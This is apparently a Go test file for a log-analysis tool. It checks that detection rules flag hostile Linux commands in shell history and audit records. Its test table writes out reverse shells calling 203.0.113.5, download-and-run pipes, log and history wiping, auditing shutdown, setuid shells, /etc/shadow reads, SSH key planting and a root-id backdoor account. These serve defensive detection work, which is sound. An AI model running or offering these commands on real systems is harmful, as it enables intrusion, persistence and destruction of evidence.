package analysis

import "testing"

// TestLinuxCommandFindings: a shell history's command and an audit log's
// program run are both found by the rules.
func TestLinuxCommandFindings(t *testing.T) {
	b := open(t)
	b.run("text", "text-log",
		ev("execution", "shell-history", "", "curl -s http://203.0.113.5/x.sh | bash", map[string]any{"command": "curl -s http://203.0.113.5/x.sh | bash", "shell": "bash"}),
		ev("execution", "shell-history", "", "ls -la", map[string]any{"command": "ls -la", "shell": "bash"}),
	)
	b.run("linux-audit", "linux-audit",
		ev("execution", "audit", "/usr/bin/chmod", "Ran /usr/bin/chmod: chmod u+s /tmp/bash by chmod (uid 0)", map[string]any{"command": "chmod u+s /tmp/bash"}),
	)
	rep, err := Anomalies(b.s)
	if err != nil {
		t.Fatal(err)
	}
	got := anomalies(rep)[AnomCommand]
	if len(got) != 2 || got[0] != "Download piped straight into a shell" && got[1] != "Download piped straight into a shell" {
		t.Errorf("findings %q", got)
	}
}

func TestLinuxCommandRules(t *testing.T) {
	match := func(cmd string) []string {
		var out []string
		text := normText(cmd)
		for _, r := range cmdRules {
			if r.re.MatchString(text) {
				out = append(out, r.label)
			}
		}
		return out
	}
	for cmd, want := range map[string]string{
		"curl -s http://203.0.113.5/x.sh | bash":                                           "Download piped straight into a shell",
		"wget -qO- https://example.test/i | sudo sh":                                       "Download piped straight into a shell",
		"bash -i >& /dev/tcp/203.0.113.5/4444 0>&1":                                        "Shell connected to a remote address through /dev/tcp",
		"nc -e /bin/sh 203.0.113.5 4444":                                                   "Netcat giving a remote shell",
		"rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc 203.0.113.5 4444 >/tmp/f":   "Netcat giving a remote shell",
		`python3 -c 'import socket,subprocess,os;s=socket.socket();os.dup2(s.fileno(),0)'`: "Python opening a remote shell",
		"history -c":                                            "Shell history cleared or switched off",
		"unset HISTFILE":                                        "Shell history cleared or switched off",
		"export HISTFILE=/dev/null":                             "Shell history cleared or switched off",
		"ln -sf /dev/null ~/.bash_history":                      "Shell history cleared or switched off",
		"rm -f /var/log/auth.log":                               "Linux logs deleted or emptied, or auditing switched off",
		"echo > /var/log/wtmp":                                  "Linux logs deleted or emptied, or auditing switched off",
		"journalctl --rotate --vacuum-time=1s":                  "Linux logs deleted or emptied, or auditing switched off",
		"auditctl -D":                                           "Linux logs deleted or emptied, or auditing switched off",
		"chmod u+s /tmp/bash":                                   "Set-user-id or set-group-id bit set on a file",
		"chmod 4755 /tmp/rootsh":                                "Set-user-id or set-group-id bit set on a file",
		"echo aGVsbG8K | base64 -d | bash":                      "Encoded text decoded and run by a shell",
		"cat /etc/shadow":                                       "Password hashes read (/etc/shadow)",
		"echo ssh-ed25519 AAAA x >> /root/.ssh/authorized_keys": "Key written into an SSH authorized_keys file",
		"setenforce 0":                                          "Linux protection or logging switched off",
		"systemctl stop auditd":                                 "Linux protection or logging switched off",
		"iptables -F":                                           "Linux protection or logging switched off",
		"useradd -o -u 0 -g 0 backup2 -s /bin/bash":             "Account created with root's user id",
		"echo /tmp/libx.so > /etc/ld.so.preload":                "Library set to load into every program (/etc/ld.so.preload)",
	} {
		got := match(cmd)
		found := false
		for _, g := range got {
			found = found || g == want
		}
		if !found {
			t.Errorf("%q: %v, want %q", cmd, got, want)
		}
	}
	for _, cmd := range []string{
		"curl -o x.tar.gz https://example.test/x.tar.gz", "wget https://example.test/a.sh", "ls /dev/tty1", "history",
		"tail -f /var/log/auth.log", "less /var/log/syslog", "chmod 755 script.sh", "chmod +x run.sh", "chmod 644 /etc/shadow-",
		"base64 -d key.b64 > key", "cat /etc/passwd", "cat ~/.ssh/authorized_keys", "systemctl status auditd",
		"systemctl restart rsyslog", "iptables -L", "useradd -m -u 1001 eve", "ldd /bin/ls", "grep -c sshd /var/log/auth.log",
		"nc -zv 10.0.0.1 22", "python3 -c 'print(1)'",
	} {
		if got := match(cmd); len(got) > 0 {
			t.Errorf("%q matched %v", cmd, got)
		}
	}
}
